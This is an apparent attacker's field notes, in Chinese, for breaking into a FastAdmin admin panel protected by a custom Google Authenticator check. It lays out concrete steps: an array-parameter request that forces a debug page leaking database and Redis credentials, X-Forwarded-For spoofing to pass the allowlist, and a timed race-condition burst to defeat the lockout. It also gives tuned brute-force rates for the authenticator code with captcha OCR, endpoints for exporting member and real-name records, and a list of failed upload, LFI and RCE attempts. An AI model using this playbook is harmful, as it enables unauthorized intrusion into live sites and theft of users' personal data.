# FastAdmin 自定义 GA 登录 — 实测细节

## 登录面

- 入口 `/master.php/index/login`；页面约 7.2KB；字段 `username password code captcha __token__ keeplogin`。
- 图形验证码：`GET /index.php?s=/captcha`（4 位，`DdddOcr(show_ad=False)` 识别）。
- 自定义 GA 校验插在 `Index::login()`：`Index.php` line 79 读 username、80 读 password、100 读 code；GA 检查在图形验证码之前。
- 文案：错误统一 `谷歌口令错误`（用户不存在也回这句）；锁定时 `请于1天后再尝试登录`，响应带 `wait:3`。

## 数组参数逼 debug

```http
POST /master.php/index/login
Content-Type: application/x-www-form-urlencoded

username[]=admin&password=123456&code=123456&keeplogin=0&__token__=<token>
```

- 500 页 `InvalidArgumentException in Request.php line 1167`，调用栈给出 `Index.php line 79/80/100`。
- Environment 段泄露：
  - `PHP_DATABASE_HOSTNAME / PHP_DATABASE_DATABASE / PHP_DATABASE_USERNAME / PHP_DATABASE_PASSWORD / PHP_DATABASE_PREFIX`
  - `PHP_REDIS_HOSTNAME / PHP_REDIS_HOSTPORT / PHP_REDIS_PASSWORD / PHP_REDIS_SELECT`
  - `PHP_ADMIN_ALLOW_DOMAIN`
- `password[]=x` 与 `code[]=x` 同样抛错，分别定位 line 80/100。

## 白名单

- `PHP_ADMIN_ALLOW_DOMAIN` 常含源站 IP、一个办公/出口 IP、一个 CDN 域名。
- 只有出口 IP 作为 `X-Forwarded-For` 能过 nginx ACL；源站 IP 和域名回 403。
- 同 /24 邻居可能放行（实测 `.1` 过、`.3` 403）；逐个试，别只试一个。

## 锁定

- 错密码累计到 `fa_admin.loginfailure`；24h 窗口内达到阈值后所有尝试回 `请于1天后再尝试登录`。
- 锁到期后第一次错密码刷新 `logintime`，再次锁 24h → 每 24h 一次尝试。
- 到期时刻 = 最后一次真实失败密码的 `logintime` + 86400；`logintime` 取自己尝试日志的秒级时间。不知道精确秒就从估计点前 3–5 分钟开始起波。
- 每波：并发预解 40 个独立会话（登录页取 `__token__` → 取图 → OCR），`threading.Barrier` 同时放行 POST；间隔 6–8s 一波。
- 到期前的波全部回 `请于1天后再尝试登录`（不写库、不消耗）；越过到期点的那一波会同时出现 `密码不正确` 与 `请于1天` —— 见到 `密码不正确` 说明冲刺生效，立刻停（此时账号已重新锁 24h）。
- 密码校验是 bcrypt（~60–100ms），`loginfailure` 的 UPDATE 在失败之后才落库 ⇒ 同时到达的请求都在旧计数上通过锁检查；实际被校验的数量受 PHP-FPM 工作进程数限制，口令按可能性排序放前面。
- 波内每个会话只够一次 POST（`__token__`/captcha 一次性），不要复用。

## 用同宿主的测试 vhost 读登录源码

同一台 BT 机器常并存测试站（不同端口、`app_debug=ON`、库名带 test）。测试站的 vendor 可能残缺，
非 root 登录直接 500（`include_once .../vendor/google/GoogleAuthenticator.php` 失败），这个 500 的 debug 页
会带出 `Index::login()` 的源码片段 —— 足以还原 GA 取码逻辑：

```php
$secret = Db::name('admin')->where('username', $username)->value('google');
if (!$secret && $username != 'root') { $secret = Db::name('admin')->where('id', 2)->value('google'); }
if ($secret && $username != 'root') { include_once APP_PATH.'/../vendor/google/GoogleAuthenticator.php'; ... }
```

⇒ 所有非 root 账号共用 admin id=2 的 secret，只有精确 `root` 豁免；secret 在 DB 里，不在源码里。

## GA 爆破吞吐（实测，单机直连）

- 100 线程、每线程独立 session、同一 token 连发：页面返回 200–420 req/s；200 线程同时建会话会大量失败并导致线程死亡，必须错峰启动 + 失败重建 session。
- **速率不是越高越好**：80 线程/326 rps 时实测 40 发采样里 35 发是 HTTP 500（PHP-FPM 打满），真正过 GA 校验的只剩 ~12%，命中率反而下降；30 线程/145 rps 稳定零错误，停手后 ~15s 站点自愈。开跑前用 20 发随机 code 采样响应构成（`谷歌口令错误` vs 5xx），5xx >10% 立即降线程。
- 200/1000 次随机码全部回 `谷歌口令错误`，无 429/461/封禁；`wait:3` 不是服务端强制延迟。
- `verifyCode($secret,$code,1)` 吃 ±1 个 30s 窗口 ⇒ 每猜 ≈3e-6；145 rps 期望 ~35 分钟一发，实测命中点 3k/17k/92k/129k/~450k 次不等，波动大，别按期望值提前收工。
- 命中判据：响应不再是 `谷歌口令错误` 且含 `验证码`/`密码`/`登录成功`；`令牌`/空响应视为会话问题。
- 命中后密码阶段：新 session + captcha OCR + 同一 code；回 `谷歌口令错误` 即码过期，立刻停。
- **图形码接口会间歇性返回 HTML 500 页而不是 PNG**：取图先验 `img[:4]==b'\x89PNG'`，OCR 用 `set_ranges("0123456789")` 并只接受 4 位结果，不满足就同会话换图重解——不做这一步通过率只有 ~33%，做了 9/9。

## 登录后（FastAdmin）

- 会员列表 JSON：`GET /master.php/user/user/index?offset=0&limit=500&sort=id&order=asc` + `X-Requested-With: XMLHttpRequest` → `{"total":...,"rows":[...]}`。
- 其它列表：`/master.php/user/auth/index`、`/master.php/user/realname/index`（同参数）。
- 导出：`/master.php/user/user/export?filter=%7B%7D&op=%7B%7D`。
- 后台入口可能是 `master.php` 而非 `admin.php`；`admin.php` 常被 nginx 前缀规则 403。

## 已堵死的旁路（不要重复投入）

- `index/ajax/lang?controllername=../../../extra/site`：新版 `Loader::parseName` + 点转斜杠，返回正常语言包。
- `index/user/_empty?name=...`：返回提示页，LFI 已修。
- `api/common/upload`：分片 `chunking=false`；文件名不参与保存路径（`md5(content).jpg`）；GD 重编码，JPEG+PHP 马被洗掉；`%00`/`::$DATA`/双扩展全部落 `.jpg`。
- `s=captcha` 的 POST：该站直接 404（路由只收 GET）；`\think\App/invokefunction`、`\think\view\driver\Php/display` 404 或被 WAF 461。
- `29906` 端口：host 反代，POST/CONNECT 全部 reset，只转 GET。
- `9905` 高防：只反代到业务端口，`?url=` 不转发；不是 forward proxy。
